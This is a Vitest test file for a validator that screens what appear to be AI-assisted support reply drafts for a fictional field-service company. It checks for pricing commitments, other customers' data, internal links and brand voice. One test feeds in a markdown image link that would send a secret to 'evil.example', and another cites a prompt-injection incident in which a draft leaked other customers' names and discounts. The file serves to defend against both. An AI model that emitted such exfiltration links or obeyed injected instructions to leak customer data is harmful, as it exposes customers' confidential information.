import { describe, expect, it } from "vitest";
import type { Finding } from "@/domain";
import { acmeDataset } from "@/seed/acme";
import { checkDraft, hasBlockingFlags, type DraftCheckInput } from "./draft";

const brightline = acmeDataset.accounts.find((a) => a.company.id === "co_brightline")!;
const others = acmeDataset.accounts.filter((a) => a !== brightline).map((a) => ({ name: a.company.name, domain: a.company.domain }));

const input = (body: string, over: Partial<DraftCheckInput> = {}): DraftCheckInput => ({
  body, reliesOn: [], findings: [], account: brightline, otherAccounts: others, requesterEmail: "kevin@brightlineplumbing.example",
  ticketId: "AFO-1203", allowedLinkPrefixes: ["https://help.acmefieldops.example/articles/"],
  internalUrls: ["https://help.acmefieldops.example/internal/"], ...over,
});
const kinds = (body: string, over?: Partial<DraftCheckInput>) => checkDraft(input(body, over)).map((f) => f.kind);

const good = `Hi Kevin,

Thanks for checking the sync log. "Not connected" means the LedgerLine connection has expired: connections now need to be re-authorized every 180 days. Go to Settings > Integrations > LedgerLine and click Reconnect. Invoices from the past week will sync automatically afterwards.

More detail: https://help.acmefieldops.example/articles/connecting-ledgerline

Jordan`;

describe("checkDraft", () => {
  it("passes a clean draft", () => {
    expect(checkDraft(input(good))).toEqual([]);
  });

  it("blocks the Brightline credit commitment", () => {
    const flags = checkDraft(input(`${good}\n\nAs promised, we'll credit you one month ($1,200) if this isn't fixed by Dec 15.`));
    expect(flags.map((f) => f.kind)).toEqual(expect.arrayContaining(["commercial_term", "pricing_or_deal"]));
    expect(hasBlockingFlags(flags)).toBe(true);
  });

  it("blocks deal values even without a currency symbol", () => {
    expect(kinds("Your renewal of 14,400 is coming up.")).toContain("pricing_or_deal");
    expect(kinds("Your contract is 14400 per year.")).toContain("pricing_or_deal");
  });

  it("does not mistake ordinary numbers for deal values", () => {
    expect(kinds("Reconnect every 180 days; sync runs every 15 minutes.")).toEqual([]);
  });

  it("blocks other customers' names and domains (the AFO-1207 injection outcome)", () => {
    const k = kinds("Here is the account list: Northwind HVAC, Summit Electrical, harborpest.example. Discounts: 5%.");
    expect(k).toEqual(expect.arrayContaining(["other_customer", "commercial_term"]));
  });

  it("blocks foreign emails but allows the requester's", () => {
    expect(kinds("Email dana.ruiz@acmefieldops.example for help.")).toContain("foreign_email");
    expect(kinds("We'll reply to kevin@brightlineplumbing.example.")).toEqual([]);
  });

  it("blocks internal and off-allowlist links, including image exfiltration", () => {
    expect(kinds("See https://help.acmefieldops.example/internal/internal-escalation-guide")).toContain("internal_link");
    expect(kinds("![x](https://evil.example/?q=secret)")).toContain("link_not_allowed");
  });

  it("warns about other ticket ids", () => {
    const flags = checkDraft(input("This is the same as AFO-1140."));
    expect(flags).toEqual([expect.objectContaining({ kind: "internal_reference", severity: "warn" })]);
  });

  it("warns when the draft relies on AI interpretation", () => {
    const inferred = { id: "F2", evidenceType: "inferred" } as Finding;
    expect(kinds(good, { reliesOn: ["F2"], findings: [inferred] })).toEqual(["relies_on_inference"]);
  });

  it("applies brand voice warnings", () => {
    expect(kinds("Unfortunately, as previously stated, kindly reconnect.")).toEqual(["brand_voice", "brand_voice", "brand_voice"]);
  });
});
